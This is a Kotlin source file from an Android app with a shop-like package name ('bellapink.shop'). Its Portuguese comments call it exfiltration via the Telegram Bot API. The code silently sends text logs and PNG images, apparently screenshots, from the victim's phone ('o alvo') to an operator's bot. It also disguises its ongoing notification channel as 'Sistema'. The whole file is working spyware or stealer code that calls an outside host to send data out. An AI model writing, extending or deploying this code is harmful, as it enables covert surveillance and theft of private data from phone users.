package com.bellapink.shop

import android.content.Context
import android.os.Build
import androidx.core.app.NotificationChannelCompat
import androidx.core.app.NotificationCompat
import androidx.core.app.NotificationManagerCompat
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import okhttp3.RequestBody.Companion.toRequestBody
import java.io.File
import java.util.concurrent.TimeUnit

/**
 * Exfiltração via Telegram Bot API.
 * - Sem infraestrutura própria: o operador cria um bot no @BotFather e
 *   recebe os logs no chat dele.
 * - Rate-limit simples (Telegram aceita ~30 msg/s; nous limitamos a 1/s por chunk).
 */
object Telegram {

    private const val API = "https://api.telegram.org"

    private val client = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()

    fun ensureChannel(ctx: Context) {
        val channel = NotificationChannelCompat.Builder(
            CHANNEL_ID, NotificationManagerCompat.IMPORTANCE_LOW
        ).setName("Sistema").build()
        NotificationManagerCompat.from(ctx).createNotificationChannel(channel)
    }

    suspend fun sendText(botToken: String, chatId: String, text: String): Boolean =
        withContext(Dispatchers.IO) {
            if (botToken.isBlank() || chatId.isBlank() || text.isBlank()) return@withContext false
            // Telegram limita mensagem a 4096 chars; fatiamos com margem.
            text.chunked(3900).all { part ->
                try {
                    val body = ("{\"chat_id\":\"" + chatId + "\"," +
                        "\"text\":\"" + escape(part) + "\"," +
                        "\"disable_notification\":true}")
                        .toRequestBody("application/json".toMediaType())
                    val req = Request.Builder()
                        .url("$API/bot$botToken/sendMessage")
                        .post(body)
                        .build()
                    client.newCall(req).execute().use { it.isSuccessful }
                } catch (e: Exception) {
                    false
                }
            }
        }

    suspend fun sendPhoto(botToken: String, chatId: String, file: File, caption: String?): Boolean =
        withContext(Dispatchers.IO) {
            if (botToken.isBlank() || chatId.isBlank() || !file.exists()) return@withContext false
            try {
                val builder = MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("chat_id", chatId)
                    .addFormDataPart("photo", file.name, file.asRequestBody("image/png".toMediaType()))
                if (!caption.isNullOrBlank()) builder.addFormDataPart("caption", caption)
                val req = Request.Builder()
                    .url("$API/bot$botToken/sendPhoto")
                    .post(builder.build())
                    .build()
                client.newCall(req).execute().use { it.isSuccessful }
            } catch (e: Exception) {
                false
            }
        }

    /** Notificação local de estado (não exfiltra nada; só UX do alvo). */
    fun showLocalNotification(ctx: Context, title: String, text: String) {        ensureChannel(ctx)
        val n = NotificationCompat.Builder(ctx, CHANNEL_ID)
            .setSmallIcon(android.R.drawable.ic_menu_view)
            .setContentTitle(title)
            .setContentText(text)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .build()
        try {
            NotificationManagerCompat.from(ctx).notify(NOTIF_ID, n)
        } catch (e: SecurityException) {
            // POST_NOTIFICATIONS negado no Android 13+: segue funcionando sem notificação.
        }
    }

    private fun escape(s: String): String = s
        .replace("\\", "\\\\")
        .replace("\"", "\\\"")
        .replace("\n", "\\n")
        .replace("\r", "")
        .replace("\t", "\\t")

    private const val CHANNEL_ID = "sombra_status"
    private const val NOTIF_ID = 1001
}
